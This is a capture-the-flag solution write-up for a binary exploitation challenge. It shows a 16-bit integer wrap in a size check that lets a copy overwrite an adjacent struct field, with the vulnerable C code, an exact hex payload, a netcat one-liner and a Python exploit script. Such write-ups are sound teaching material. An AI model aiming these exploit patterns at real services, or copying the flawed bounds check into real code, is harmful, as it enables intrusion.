# Wrapped Allocation — Solution

**Category:** Pwn | **Points:** 250 | **Type:** DynamicContainer (isolated TCP service, `fixture.c` provided)

## Flag

Not recorded in our notes. The flag is per-team and dynamic, so run the exploit below against your live instance to get it. The README gives the format as `PCC{64 uppercase hex}`. Our other solved fixtures returned flags with a `TAS{…}` prefix.

---

## Vulnerability / Concept

**16-bit integer wrap in a size calculation → the copy overflows `storage[16]` into `gate`.**

The importer reads a record `count` from the first 2 bytes and computes the allocation as `size = (uint16_t)(count * 16)`. A `uint16_t` wraps modulo 65 536, so `count = 4096` (`0x1000`) gives `4096 * 16 = 65536 → 0`, which passes the `size > 16` limit. The size check is the only gate. The actual copy uses **your real byte count** (capped at `sizeof(s)` = 20), so the 4 bytes after `storage[16]`, the field `gate`, are under your control. Set `gate = 0x77aa55cc` to reach `win()`.

### Vulnerable code (from `fixture.c`, reformatted)

```c
/* request line = ASCII hex, 2 chars per byte -> data[], n = byte count */
for (i = 0; line[i] && line[i+1] && n < sizeof(data); i += 2) { ... data[n++] = x; }

struct {
    unsigned char storage[16];    // +0
    uint32_t      gate;           // +16  <- target 0x77aa55cc
} s;                              // sizeof(s) = 20
unsigned int count; uint16_t size;
memset(&s, 0, sizeof(s));
if (n < 2) return 0;
count = data[0] | (data[1] << 8);          // little-endian u16 from first 2 bytes
size  = (uint16_t)(count * 16);            // BUG: 0x1000*16 = 0x10000 -> 0
if (size > 16) return 0;                   // 0 > 16 ? no -> passes
if (n - 2 > sizeof(s)) n = sizeof(s) + 2;  // copy capped at 20, the WHOLE struct
memcpy(s.storage, data + 2, n - 2);        // bytes 16..19 of body -> gate
if (s.gate == 0x77aa55cc) win();           // win() -> puts(flag)
```

---

## Step-by-step Procedure

1. **Read the protocol.** The request line is **hex text** (2 hex chars per byte) ending in `\n`.
2. **Understand the record format:** byte 0–1 = `count` (u16 little-endian), bytes 2.. = record body copied into `s`.
3. **Make the size check pass with a wrap.** We need `(count * 16) mod 65536 <= 16`. Pick `count = 0x1000` (4096): `4096 * 16 = 65536 ≡ 0`. As little-endian bytes that is `00 10`.
4. **Build the body (20 bytes):**
   - 16 bytes filler for `storage` (e.g. `00` × 16)
   - `0x77aa55cc` little-endian = `cc 55 aa 77` for `gate`
5. **Concatenate** to `00 10 | 00×16 | cc 55 aa 77` (22 bytes = 44 hex chars) and send it as one line.
6. **Read the reply** after `Send one request line`. It is the flag.

---

## Key Insight

> The size is checked in a 16-bit variable, so `4096` records "need" 0 bytes. The copy length comes from the request itself, not from `size`, and its cap is `sizeof(s)` (the whole struct including `gate`), not `sizeof(storage)`. The 4 bytes past `storage` are always attacker-controlled.

Note: because the copy never uses `size`, any `count` with `count*16 mod 65536 ≤ 16` works, including `count = 0` or `1` (`0000…` / `0100…`). We confirmed `count = 0` locally. `count = 0x1000` is the intended "wrapped allocation" answer.

---

## Payload / Commands

### Exact payload (44 hex chars = 22 bytes)

```
001000000000000000000000000000000000cc55aa77
```

Broken down:

```
0010                                count = 0x1000 (LE) -> size = (uint16)(0x10000) = 0
00000000000000000000000000000000    storage[16]
cc55aa77                            gate = 0x77aa55cc (LE)
```

### Netcat one-liner

```bash
printf '001000000000000000000000000000000000cc55aa77\n' | nc HOST PORT
```

### Python exploit (same as `exploit.py`)

```python
#!/usr/bin/env python3
import socket, struct, sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 1337

payload  = struct.pack("<H", 0x1000)        # count = 4096 -> 4096*16 wraps to 0
payload += b"\x00" * 16                     # storage[16]
payload += struct.pack("<I", 0x77aa55cc)    # gate
assert payload.hex() == "001000000000000000000000000000000000cc55aa77"

s = socket.create_connection((HOST, PORT))
print("[*] Banner:", s.recv(1024).decode().strip())
s.sendall(payload.hex().encode() + b"\n")
print("[+] Flag:", s.recv(4096).decode().strip())
s.close()
```

Run: `python3 exploit.py HOST PORT`

Arithmetic check: `python3 -c "print((0x1000*16) & 0xFFFF)"` → `0`.

---

## Verification

1. **Local test** (Linux/WSL):
   ```bash
   gcc -w -o wa fixture.c
   printf 'PCC{TEST}\n001000000000000000000000000000000000cc55aa77\n' | ./wa
   # -> Send one request line
   # -> PCC{TEST}
   ```
   We ran this locally and it printed the test flag. The `count = 0` variant (`0000` + same body) did too.
2. **Sanity check:** `count = 2` (`0200…`) gives `size = 32 > 16`, and the program exits with no output. This is the check the wrap gets around.
3. **Live:** the reply after the banner is `<PREFIX>{` + 64 uppercase hex + `}`. Submit it on the platform.
